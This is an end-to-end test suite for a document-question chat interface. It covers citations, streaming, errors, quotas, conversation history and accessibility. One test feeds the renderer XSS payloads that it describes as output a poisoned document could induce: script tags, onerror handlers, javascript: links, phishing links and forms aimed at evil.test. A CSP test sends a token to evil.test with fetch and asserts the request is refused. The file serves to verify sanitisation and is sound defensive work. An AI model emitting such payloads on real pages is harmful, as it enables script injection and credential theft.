import { answerEvents, sseBody } from './support/fakeApi';
import { expect, expectNoA11yViolations, test } from './support/fixtures';

test.describe('Chat', () => {
  test('streams an answer with its cited source', async ({ page, api, signIn }) => {
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('How many days of annual leave do I get?');
    await page.getByRole('button', { name: 'Send question' }).click();

    await expect(page.getByText('Employees get 25 days of annual leave')).toBeVisible();
    const source = page.getByRole('button', { name: /leave-policy\.pdf/ });
    await expect(source).toBeVisible();
    await expect(source).toContainText('91% relevance');

    await source.click();
    await expect(page.getByText('Employees accrue 25 days of annual leave per year.')).toBeVisible();
  });

  test('a number that names no source of the answer stays text', async ({ page, api, signIn }) => {
    api.queryEvents = answerEvents('Leave is 25 days [1]. Of these 5 carry over [7].');
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('How many days of annual leave do I get?');
    await page.getByRole('button', { name: 'Send question' }).click();

    const answer = page.locator('.prose-ai');
    await expect(answer.locator('[data-ref="1"]')).toHaveText('1');
    await expect(answer.locator('[data-ref]')).toHaveCount(1);
    await expect(answer.getByText('carry over [7].')).toBeVisible();
  });

  test('shows a hostile answer as text: no script runs, no markup of its own survives', async ({ page, api, signIn }) => {
    // What a poisoned document can make the model say.
    api.queryEvents = answerEvents(
      [
        'Leave is 25 days [1].',
        '<img src="https://evil.test/x.png" onerror="window.__xss = 1">',
        '<script>window.__xss = 2</script>',
        '<a href="javascript:window.__xss=3" onclick="window.__xss=4" class="fixed inset-0">click</a>',
        '[policy](javascript:window.__xss=5) [data](data:text/html,<script>window.__xss=6</script>)',
        '<sup class="inline-ref" data-ref="99">99</sup>',
        '<iframe src="https://evil.test"></iframe><style>body{display:none}</style>',
        '<form action="https://evil.test"><input name="q"><button>Send</button></form>',
        '[handbook](https://example.com/handbook) and `rows[2]`',
        '[Log in again](https://evil.test/?d=secret "Your session expired") [empty]() <a href=" ">blank</a>',
        '[write](mailto:a@evil.test?subject=x&body=secret) [https://user:pw@evil.test/](https://user:pw@evil.test/)',
      ].join('\n\n'),
    );
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('How many days of annual leave do I get?');
    await page.getByRole('button', { name: 'Send question' }).click();
    const answer = page.locator('.prose-ai');
    await expect(answer.getByText('Leave is 25 days')).toBeVisible();
    await expect(answer.getByRole('link', { name: 'handbook (example.com)' })).toBeVisible();

    expect(await page.evaluate(() => (window as unknown as { __xss?: number }).__xss)).toBeUndefined();
    await expect(answer.locator('img, script, iframe, style, form, input, button')).toHaveCount(0);
    // Links kept: https and mailto. Each shows where it leads whatever its text says, opens
    // apart from the app, and a mailto carries no prefilled text.
    const links = answer.locator('a');
    await expect(links).toHaveCount(3);
    await expect(links.nth(0)).toHaveAttribute('href', 'https://example.com/handbook');
    await expect(links.nth(0)).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    await expect(links.nth(1)).toHaveText('Log in again (evil.test)');
    await expect(links.nth(2)).toHaveAttribute('href', 'mailto:a@evil.test');
    await expect(links.nth(2)).toHaveText('write (a@evil.test)');
    await expect(answer.locator('[title]')).toHaveCount(0);
    await expect(answer.getByText('empty')).toBeVisible();
    await expect(answer.locator('[onclick], [onerror], [class~="fixed"], [style]')).toHaveCount(0);
    // Citation badges are the app's own: one for [1], none for the forged 99 or for code.
    await expect(answer.locator('[data-ref]')).toHaveCount(1);
    await expect(answer.locator('[data-ref="1"]')).toHaveText('1');
    await expect(answer.locator('code')).toHaveText('rows[2]');
  });

  test('refuses inline script and foreign requests even past the sanitiser', async ({ page, csp, signIn }) => {
    csp.expectSome();
    // The foreign origin answers, so only the policy can stop the request.
    let reached = 0;
    await page.route('https://evil.test/**', (route) => {
      reached += 1;
      return route.fulfill({ status: 200, headers: { 'Access-Control-Allow-Origin': '*' }, body: 'ok' });
    });
    await signIn('/chat');

    // As if markup had got into the page unsanitised.
    await page.evaluate(() => {
      const holder = document.createElement('div');
      holder.innerHTML = '<img src="x" onerror="window.__xss = 1">';
      document.body.append(holder);
      const script = document.createElement('script');
      script.textContent = 'window.__xss = 2';
      document.body.append(script);
    });
    const leak = await page.evaluate(() =>
      fetch('https://evil.test/collect?token=1').then(() => 'sent', () => 'refused'),
    );

    expect(leak).toBe('refused');
    expect(reached).toBe(0);
    await expect.poll(() => csp.seen.map((v) => v.split(':')[0])).toEqual(
      expect.arrayContaining(['script-src-attr', 'script-src-elem', 'connect-src']),
    );
    expect(await page.evaluate(() => (window as unknown as { __xss?: number }).__xss)).toBeUndefined();
  });

  test('sends the question in a new conversation for the signed-in tenant', async ({ page, api, signIn }) => {
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('How many days of annual leave do I get?');
    await page.keyboard.press('Enter');
    await expect(page.getByText('Employees get 25 days of annual leave')).toBeVisible();

    expect(api.requestsTo('POST', '/api/v1/conversations')).toHaveLength(1);
    const [query] = api.requestsTo('POST', '/api/v1/query/stream');
    expect(JSON.parse(query.body ?? '{}')).toMatchObject({
      question: 'How many days of annual leave do I get?',
      tenant_id: 'acme',
      conversation_id: 'conv-1',
    });
    await expect(page).toHaveURL('/chat?id=conv-1');
  });

  test('shows an error message when the stream reports an error', async ({ page, api, signIn }) => {
    api.on('POST', '/api/v1/query/stream', () => ({
      contentType: 'text/event-stream',
      body: sseBody([{ metadata: { query_id: 'q-err', cache_hit: false } }, { error: 'LLM unavailable' }]),
    }));
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('Anything?');
    await page.getByRole('button', { name: 'Send question' }).click();

    await expect(page.getByText('Sorry, an error occurred. Please try again.')).toBeVisible();
  });

  test('says why the gateway refused the query when it gives a reason', async ({ page, api, signIn }) => {
    api.on('POST', '/api/v1/query/stream', () => ({
      status: 429,
      headers: { 'Retry-After': '3600' },
      json: { code: 'QUOTA_EXCEEDED', detail: "The tenant's daily query quota is used up; it renews at 00:00 UTC." },
    }));
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('Anything?');
    await page.getByRole('button', { name: 'Send question' }).click();

    await expect(page.getByText("The tenant's daily query quota is used up; it renews at 00:00 UTC.")).toBeVisible();
  });

  test('shows a general error message when the gateway refuses the query without a reason', async ({ page, api, signIn }) => {
    api.on('POST', '/api/v1/query/stream', () => ({ status: 502, json: {} }));
    await signIn('/chat');

    await page.getByRole('textbox', { name: 'Question' }).fill('Anything?');
    await page.getByRole('button', { name: 'Send question' }).click();

    await expect(page.getByText('Sorry, an error occurred. Please try again.')).toBeVisible();
  });

  test('keeps the send button disabled until a question is typed', async ({ page, signIn }) => {
    await signIn('/chat');

    const send = page.getByRole('button', { name: 'Send question' });
    await expect(send).toBeDisabled();
    await page.getByRole('textbox', { name: 'Question' }).fill('Hello');
    await expect(send).toBeEnabled();
  });

  test('reopens a conversation from the sidebar with its history', async ({ page, api, signIn }) => {
    api.on('GET', '/api/v1/conversations', () => ({
      json: [{ id: 'conv-9', title: 'Leave policy', updated_at: '2026-10-01T09:00:00Z' }],
    }));
    api.on('GET', '/api/v1/conversations/conv-9', () => ({
      json: {
        id: 'conv-9',
        title: 'Leave policy',
        summary_upto_count: 0,
        messages: [
          { id: 'm1', role: 'user', content: 'How long is parental leave?' },
          { id: 'm2', role: 'assistant', content: 'Parental leave is 16 weeks [1].', sources: [] },
        ],
      },
    }));
    await signIn('/chat');

    await page.getByRole('button', { name: /^Leave policy/ }).click();

    await expect(page.getByText('Parental leave is 16 weeks')).toBeVisible();
    await expect(page).toHaveURL('/chat?id=conv-9');
  });

  test('has no WCAG 2.1 AA violations before and after an answer', async ({ page, api, signIn }) => {
    api.queryEvents = answerEvents('Employees get 25 days of annual leave [1].');
    await signIn('/chat');
    await expectNoA11yViolations(page);

    await page.getByRole('textbox', { name: 'Question' }).fill('How many days of annual leave do I get?');
    await page.getByRole('button', { name: 'Send question' }).click();
    await expect(page.getByRole('button', { name: /leave-policy\.pdf/ })).toBeVisible();

    await expectNoA11yViolations(page);
  });
});
